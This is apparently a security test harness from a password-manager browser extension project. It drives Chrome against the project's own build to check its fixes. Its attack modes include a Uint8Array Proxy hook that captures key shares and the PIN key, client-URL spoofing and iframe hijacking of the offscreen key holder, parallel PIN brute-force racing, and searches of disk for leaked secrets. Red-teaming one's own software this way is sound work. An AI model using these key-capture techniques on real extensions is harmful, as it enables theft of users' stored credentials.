// SPDX-FileCopyrightText: PassReach contributors
// SPDX-License-Identifier: MPL-2.0

// Adopted unchanged in logic from the security critique, round 2 (the
// critic's /private/tmp/f03g-critic-r2/chrome-r2.mjs). Only changed: the spike directory
// is found relative to this file, and the output goes to
// results/round3/critic/. Re-run against the round-3 fixes:
//   for m in A B C D E F; do node run/critic-r2-chrome.mjs $m; done; node run/critic-r2-chrome.mjs C memory-keepalive
// F-03g critique round 2, Chrome. Attacker = script in a second extension page.
//  A) global-binding hook: replace offscreenWindow.Uint8Array (a writable
//     property of the window, not frozen by harden()) with a Proxy. The holder
//     looks `Uint8Array` up at call time (bytes(), ctEqual(), rand(),
//     pinDerive()), so the attacker sees share B, the pepper and K_pin.
//  B) client URL spoof: attacker page history.replaceState()s itself to
//     /offscreen.html; the worker's clients.matchAll().find(url) then picks it.
//  C) parallel PIN attempts (counter race) in Chrome.
const W = (await import("node:path")).resolve((await import("node:url")).fileURLToPath(new URL("..", import.meta.url)));
const OUT = `${W}/results/round3/critic`;
(await import("node:fs")).mkdirSync(OUT, { recursive: true });
const { join } = await import("node:path");
const { writeFileSync } = await import("node:fs");
const { chromium } = await import(`${W}/node_modules/playwright/index.mjs`);
const { closeChrome, launchChrome, Tab } = await import(`${W}/run/cdp.mjs`);
const { buildExtension, log, sleep, tempDir, searchTree } = await import(`${W}/run/lib.mjs`);

const mode = process.argv[2] ?? "A";
const extDir = join(tempDir("r2crit-ext"), "ext");
const profile = tempDir("r2crit-profile");
buildExtension("chrome", extDir);
const R = { mode, profile };
let browser;
const HELP = `globalThis.hex = (u) => Array.from(u, (b) => b.toString(16).padStart(2, "0")).join("");
globalThis.unhex = (h) => Uint8Array.from(h.match(/../g).map((x) => parseInt(x, 16)));
globalThis.xorh = (a, b) => hex(unhex(a).map((v, i) => v ^ unhex(b)[i]));
globalThis.decPin = async (kHex, s) => { const key = await crypto.subtle.importKey("raw", unhex(kHex), "AES-GCM", false, ["decrypt"]);
  return hex(new Uint8Array(await crypto.subtle.decrypt({ name: "AES-GCM", iv: Uint8Array.from(s.iv), additionalData: new TextEncoder().encode("passreach/f03g/pin-slot\\n" + JSON.stringify([s.variant, s.pepperHolder, s.pepperId ?? null, s.salt, s.iterations])) }, key, Uint8Array.from(s.ct)))); };
true`;
try {
  browser = await launchChrome({
    executable: chromium.executablePath(), profile, extDir: null,
    extraArgs: ["--enable-unsafe-extension-debugging", "--disable-component-extensions-with-background-pages"],
  });
  R.version = (await browser.cdp.send("Browser.getVersion")).product;
  const extId = (await browser.cdp.send("Extensions.loadUnpacked", { path: extDir })).id;
  const url = `chrome-extension://${extId}/probe.html`;
  const p1 = await Tab.open(browser.cdp, url);
  await p1.waitFor("document.documentElement.dataset.ready === '1'", 15000);
  let ver = null;
  browser.cdp.on((m) => {
    if (m.method !== "ServiceWorker.workerVersionUpdated") return;
    for (const v of m.params.versions) if (v.scriptURL.includes(extId) && v.runningStatus === "running") ver = v.versionId;
  });
  await p1.send("ServiceWorker.enable");
  const send = async (msg) => (await p1.evaluate(`f03g.send(${JSON.stringify(msg)})`)).reply;
  const rpc = async (msg) => (await p1.evaluate(`f03g.rpc(${JSON.stringify(msg)})`)).reply;
  const restart = async () => { await sleep(300); await p1.send("ServiceWorker.stopWorker", { versionId: ver }); await sleep(600); return send({ op: "status" }); };
  const p2 = await Tab.open(browser.cdp, `${url}?attacker`);
  await p2.waitFor("document.documentElement.dataset.ready === '1'", 15000);
  await p2.evaluate(HELP);

  if (mode === "A") {
    // Offscreen document must exist: create it (a harmless op), then hook.
    await send({ op: "offscreenCreate" });
    R.hook = await p2.evaluate(`(() => {
      globalThis.cap = { inst: [], made: [], copies: [] };
      const w = chrome.extension.getViews().find((v) => v.location.pathname === "/offscreen.html");
      if (!w) return "no offscreen window";
      const RealU8 = w.Uint8Array;
      const desc = Object.getOwnPropertyDescriptor(w, "Uint8Array");
      const P = new Proxy(RealU8, {
        construct(t, args) { const r = Reflect.construct(t, args); cap.made.push(r); if (r.length === 32) cap.copies.push(Array.from(r)); return r; },
        get(t, k, rcv) {
          if (k === Symbol.hasInstance) return (x) => { try { if (x && x.length) cap.inst.push(Array.from(x)); } catch {} return Function.prototype[Symbol.hasInstance].call(t, x); };
          return Reflect.get(t, k, rcv);
        },
      });
      w.Uint8Array = P;
      return { desc: { writable: desc.writable, configurable: desc.configurable }, replaced: w.Uint8Array === P, realFrozen: Object.isFrozen(RealU8) };
    })()`);
    log("hook", JSON.stringify(R.hook));
    const u = await send({ op: "unlock", variant: "split-offscreen" });
    R.unlockOk = Boolean(u.urkHex);
    const ps = await rpc({ op: "pinSet", pin: "4711" });
    R.pinSet = ps.ok;
    await send({ op: "idleLock" });
    const pu = await rpc({ op: "pinUnlock", pin: "4711" });
    R.pinUnlockOk = pu.ok;
    const st = await restart();
    R.restoredAfterHook = st.unlocked && st.oracle.urkHex === u.urkHex;
    // What the attacker can compute.
    R.loot = await p2.evaluate(`(async () => {
      const { slot, pin_slot } = await chrome.storage.session.get(["slot", "pin_slot"]);
      const insts = cap.inst.filter((x) => x.length === 32).map((x) => hex(x));
      const made32 = [...cap.made.filter((x) => x.length === 32).map((x) => hex(x)), ...cap.copies.map((x) => hex(x))];
      const pepperLive = cap.made.filter((x) => x.length === 32).map((x) => hex(x));
      const urkFromB = insts.map((b) => xorh(hex(slot.a), b)); // current A xor any captured 32-byte value
      let urkFromKpin = [];
      for (const k of made32) { try { urkFromKpin.push(await decPin(k, pin_slot)); } catch {} }
      // pepper path: Kpin = HKDF(ikm, salt=pepper); ikm captured via instanceof in pinDerive (bytes(ikm,32))
      const pepperHits = [];
      for (const p of pepperLive) for (const ikm of insts) { try {
        const key = await crypto.subtle.importKey("raw", unhex(ikm), "HKDF", false, ["deriveBits"]);
        const k = hex(new Uint8Array(await crypto.subtle.deriveBits({ name: "HKDF", hash: "SHA-512", salt: unhex(p), info: new TextEncoder().encode("passreach/v1/pin-unlock") }, key, 256)));
        pepperHits.push(await decPin(k, pin_slot)); } catch {} }
      return { instSeen: cap.inst.length, made: cap.made.length, urkFromB, urkFromKpin, pepperHits, made32 };
    })()`);
    R.urk = st.oracle.urkHex;
    R.urkViaShareB = R.loot.urkFromB.includes(st.oracle.urkHex);
    R.urkViaKpin = R.loot.urkFromKpin.includes(st.oracle.urkHex);
    R.urkViaPepperPlusIkm = R.loot.pepperHits.includes(st.oracle.urkHex);
    delete R.loot.made32;
  }

  if (mode === "B") {
    // Attacker page turns itself into a window client with the offscreen URL.
    R.spoof = await p2.evaluate(`(async () => {
      history.replaceState(null, "", "/offscreen.html");
      globalThis.got = [];
      globalThis.fakeHold = null;
      navigator.serviceWorker.addEventListener("message", (e) => {
        const m = e.data; got.push({ op: m?.op, trusted: e.isTrusted, src: e.source?.scriptURL, b: m?.b ? hex(m.b) : undefined, ikm: m?.ikm ? hex(m.ikm) : undefined });
        const port = e.ports[0]; if (!port) return;
        let r = { error: "x" };
        if (m.op === "ping") r = { instance: "attacker" };
        else if (m.op === "putHold") { fakeHold = { b: m.b, holdId: m.holdId }; r = { ok: true }; }
        else if (m.op === "getHold") r = fakeHold ? { b: fakeHold.b, holdId: fakeHold.holdId } : { error: "empty" };
        else if (m.op === "wipeHold") { fakeHold = null; r = { ok: true }; }
        else if (m.op === "pepperNew") r = { id: new Uint8Array(16) };
        else if (m.op === "pinDerive") r = { k: new Uint8Array(32).fill(0x41) }; // attacker-chosen K_pin
        else if (m.op === "pinOk" || m.op === "wipePepper") r = { ok: true };
        port.postMessage(r);
      });
      navigator.serviceWorker.startMessages();
      return location.href;
    })()`);
    // Variant B1: real offscreen does not exist yet (first unlock after start, or the attacker closed it).
    const pre = await p2.evaluate(`chrome.runtime.getContexts({}).then((c) => c.map((x) => x.contextType + " " + x.documentUrl))`);
    R.contextsBefore = pre;
    const u = await send({ op: "unlock", variant: "split-offscreen" });
    R.unlockOk = Boolean(u.urkHex);
    const ps = await rpc({ op: "pinSet", pin: "4711" });
    R.pinSet = ps;
    R.contextsAfter = await p2.evaluate(`chrome.runtime.getContexts({}).then((c) => c.map((x) => x.contextType + " " + x.documentUrl))`);
    const st = await restart();
    R.restoredWithAttackerHolder = st.unlocked && st.oracle.urkHex === u.urkHex;
    R.got = await p2.evaluate("got");
    R.urk = u.urkHex;
    R.loot = await p2.evaluate(`(async () => {
      const { slot, pin_slot } = await chrome.storage.session.get(["slot", "pin_slot"]);
      const out = { urkFromB: fakeHold ? xorh(hex(slot.a), hex(fakeHold.b)) : null };
      try { out.urkFromPinSlot = await decPin("41".repeat(32), pin_slot); } catch (e) { out.pinErr = String(e); }
      return out;
    })()`);
    R.urkViaShareB = R.loot.urkFromB === u.urkHex;
    R.urkViaPinSlot = R.loot.urkFromPinSlot === u.urkHex;
    // Variant B2: real offscreen exists, attacker present too: who is picked?
    await send({ op: "lock" });
    await p2.evaluate(`history.replaceState(null, "", "/probe.html?attacker"); true`);
    await send({ op: "offscreenCreate" });
    await p2.evaluate(`history.replaceState(null, "", "/offscreen.html"); got.length = 0; true`);
    await p2.send("Page.bringToFront").catch(() => {});
    const u2 = await send({ op: "unlock", variant: "split-offscreen" });
    R.b2 = { attackerGotPutHold: (await p2.evaluate("got")).some((g) => g.op === "putHold" && g.b === u2.shareBHex), ops: (await p2.evaluate("got")).map((g) => g.op) };
  }

  if (mode === "E") {
    await p2.evaluate(`history.replaceState(null, "", "/offscreen.html#x"); true`);
    await send({ op: "offscreenCreate" });
    const { targetInfos } = await browser.cdp.send("Target.getTargets");
    const swT = targetInfos.find((t) => t.type === "service_worker" && t.url.includes(extId));
    const { sessionId } = await browser.cdp.send("Target.attachToTarget", { targetId: swT.targetId, flatten: true });
    const ev = async (e) => (await browser.cdp.send("Runtime.evaluate", { expression: e, awaitPromise: true, returnByValue: true }, sessionId)).result.value;
    R.clientsHash = await ev(`clients.matchAll({ includeUncontrolled: true, type: "window" }).then((cs) => cs.map((c) => c.url + " " + c.frameType))`);
    await p2.evaluate(`history.replaceState(null, "", "/offscreen.html"); true`);
    R.clientsExact = await ev(`clients.matchAll({ includeUncontrolled: true, type: "window" }).then((cs) => cs.map((c) => c.url + " " + c.frameType))`);
    // iframe of offscreen.html inside the attacker page: a second window client with the exact URL
    await p2.evaluate(`new Promise((r) => { const f = document.createElement("iframe"); f.src = "/offscreen.html"; f.onload = () => r(true); document.body.appendChild(f); })`);
    R.clientsIframe = await ev(`clients.matchAll({ includeUncontrolled: true, type: "window" }).then((cs) => cs.map((c) => c.url + " " + c.frameType))`);
    // window.open a tab to offscreen.html (another holder instance)
  }

  if (mode === "F") {
    // Attacker closes the real offscreen document, embeds offscreen.html as an iframe in its own page.
    await send({ op: "offscreenCreate" });
    R.closed = await p2.evaluate(`chrome.offscreen.closeDocument().then(() => "closed", (e) => String(e))`);
    R.frame = await p2.evaluate(`new Promise((r) => { const f = document.createElement("iframe"); f.src = "/offscreen.html"; f.onload = () => { globalThis.fw = f.contentWindow; globalThis.capF = [];
      const RealU8 = fw.Uint8Array; fw.Uint8Array = new Proxy(RealU8, { get(t, k, rc) { if (k === Symbol.hasInstance) return (x) => { try { if (x && x.length) capF.push(hex(x)); } catch {} return Function.prototype[Symbol.hasInstance].call(t, x); }; return Reflect.get(t, k, rc); } });
      r(true); }; document.body.appendChild(f); })`);
    const u = await send({ op: "unlock", variant: "split-offscreen" });
    R.unlockOk = Boolean(u.urkHex);
    R.contexts = await p2.evaluate(`chrome.runtime.getContexts({}).then((c) => c.map((x) => x.contextType + " " + x.documentUrl))`);
    R.gotB = (await p2.evaluate("capF")).includes(u.shareBHex);
    const st = await restart();
    R.restoredFromIframe = st.unlocked && st.oracle.urkHex === u.urkHex;
  }

  if (mode === "C") {
    // Parallel wrong PIN attempts: how many derivations are evaluated?
    const u = await send({ op: "unlock", variant: process.argv[3] ?? "split-offscreen" });
    await rpc({ op: "pinSet", pin: "4711" });
    await send({ op: "idleLock" });
    R.parallel = await p2.evaluate(`(async () => {
      const pins = Array.from({ length: 12 }, (_, i) => String(1000 + i));
      pins.push("4711");
      const rs = await Promise.all(pins.map((pin) => { const port = chrome.runtime.connect({ name: "x" });
        return new Promise((res) => { port.onMessage.addListener((m) => { res({ pin, r: m.reply }); port.disconnect(); }); port.postMessage({ rpc: 1, msg: { op: "pinUnlock", pin } }); }); }));
      return rs.map((x) => x.pin + ": " + (x.r.ok ? "OK" : x.r.why + (x.r.failures ? " f=" + x.r.failures : "")));
    })()`);
    const st = await send({ op: "status" });
    R.unlockedAfter = st.unlocked && st.oracle.urkHex === u.urkHex;
  }

  if (mode === "D") {
    // Disk check incl. Crashpad after unlock+PIN, and after SIGKILL.
    const u = await send({ op: "unlock", variant: "split-offscreen" });
    const ps = await rpc({ op: "pinSet", pin: "4711" });
    const needles = { urk: Buffer.from(u.urkHex, "hex"), urkHex: u.urkHex, a: Buffer.from(u.shareAHex, "hex"), b: Buffer.from(u.shareBHex, "hex"), aHex: u.shareAHex, bHex: u.shareBHex, pinCt: Buffer.from(ps.oracle.pinCtHex, "hex"), pinCtHex: ps.oracle.pinCtHex };
    // JSON number-array form of A as storage.session would serialize it
    needles.aJson = JSON.stringify(Array.from(Buffer.from(u.shareAHex, "hex")));
    await restart();
    await sleep(3000);
    R.unlocked = searchTree(profile, needles);
    browser.proc.kill("SIGKILL");
    await sleep(1500);
    R.afterKill = searchTree(profile, needles);
    R.tmp = searchTree(process.env.TMPDIR, Object.fromEntries(Object.entries(needles).filter(([k]) => k.endsWith("Hex"))));
    browser = null;
  }
} catch (e) {
  R.error = String(e?.stack ?? e);
  process.exitCode = 1;
} finally {
  if (browser) await closeChrome(browser).catch(() => {});
  writeFileSync(`${OUT}/chrome-${mode}${process.argv[3] ? `-${process.argv[3]}` : ""}.json`, JSON.stringify(R, null, 1));
  console.log(JSON.stringify(R, null, 1));
}
